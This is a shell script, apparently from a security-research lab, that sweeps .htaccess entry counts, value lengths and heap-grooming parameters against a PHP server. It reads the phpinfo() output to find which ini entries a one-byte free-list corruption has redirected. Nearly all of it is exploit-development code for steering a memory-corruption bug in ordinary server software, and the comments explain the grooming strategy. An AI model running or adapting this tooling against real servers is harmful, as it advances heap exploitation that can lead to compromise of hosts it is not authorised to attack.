#!/bin/sh
# Read back every .htaccess-driven ini entry through phpinfo(), across .htaccess geometries.
#
# cfg.php calls phpinfo(INFO_CONFIGURATION), so an entry's Local Value column is PHP printing the
# text of the zend_string the entry points at. mkht2.py gives entry i the text 8 x ('A'+i) + ruler,
# so the multiset of ruler strings in a response says exactly which entries still point at their own
# text. A one-byte free-list corruption that redirects an entry's value pointer changes one entry's
# printed text, which this sees directly: it is a per-entry readback, not a body-length guess.
#
# The entry geometry is the variable because the corrupted word has to land on an entry that is
# still owned. Entry count and value length set both the chunk sizes the .htaccess parse allocates
# and how many chunks sit between the freed one and the entries.
#
# -ckchar is swept too: entry 2's .htaccess text and the default Cookie text are both CCCCCCCC plus
# the ruler, and a first pass showed the handler warning ignores -ckchar entirely, so the Cookie is
# not currently the source of any printed entry.
#
# usage: [BASE=8760] [COUNTS="7 26 60"] [LENS="16 24 28 31"] [GROOMS="0 8 26"] sh tmp/lab/phpdiff.sh
set -u
cd . || exit 1
LAB=tmp/lab
DOC=$PWD/$LAB/htdocs
OUT=$LAB/phpdiff.out
: > "$OUT"
NEXT="${BASE:-8760}"
COUNTS="${COUNTS:-7 26 60}"
LENS="${LENS:-16 24 28 31}"
GROOMS="${GROOMS:-0 8 26}"
CHARS="${CHARS:-C Z}"

probe() {
    label="$1"; shift
    port=$NEXT
    NEXT=$((NEXT + 1))
    dir=$PWD/$LAB/pd/$label
    rm -rf "$dir"; mkdir -p "$dir"
    PORT=$port DOC=$DOC N=1 TAG="pd_$label" \
        ARGS="-timeout 40s -repeat 1 -path /cfg.php -dump $dir $*" \
        sh $LAB/fast.sh >/dev/null 2>&1
    body=$(ls "$dir"/*.html 2>/dev/null | head -1)
    if [ -z "$body" ]; then
        echo "NORESP $label port=$port" | tee -a "$OUT"
        return
    fi
    size=$(wc -c < "$body" | tr -d ' ')
    sig=$(grep -oE '[A-Za-z0-9/_.+-]{6,40}0123456789ABCDEF' "$body" | sort | uniq -c | tr -d ' \n')
    n=$(grep -oE '[A-Za-z0-9/_.+-]{6,40}0123456789ABCDEF' "$body" | wc -l | tr -d ' ')
    echo "SHAPE $label size=$size n=$n sig=$sig" | tee -a "$OUT"
}

for cnt in $COUNTS; do
    for len in $LENS; do
        spec=$LAB/pd-spec-$cnt-$len.json
        printf '{"len":%d,"count":%d}\n' "$cnt" "$len" > "$spec"
        python3 $LAB/mkht2.py "$spec" >/dev/null 2>&1
        for g in $GROOMS; do
            for ch in $CHARS; do
                probe "c${cnt}_l${len}_g${g}_$ch" -chunked -mode mix -cmode progress \
                    -size 1048576 -ckgroom "$g" -cklen "$len" -ckchar "$ch" -ckurl
            done
        done
    done
done

echo "PHPDIFFDONE" | tee -a "$OUT"
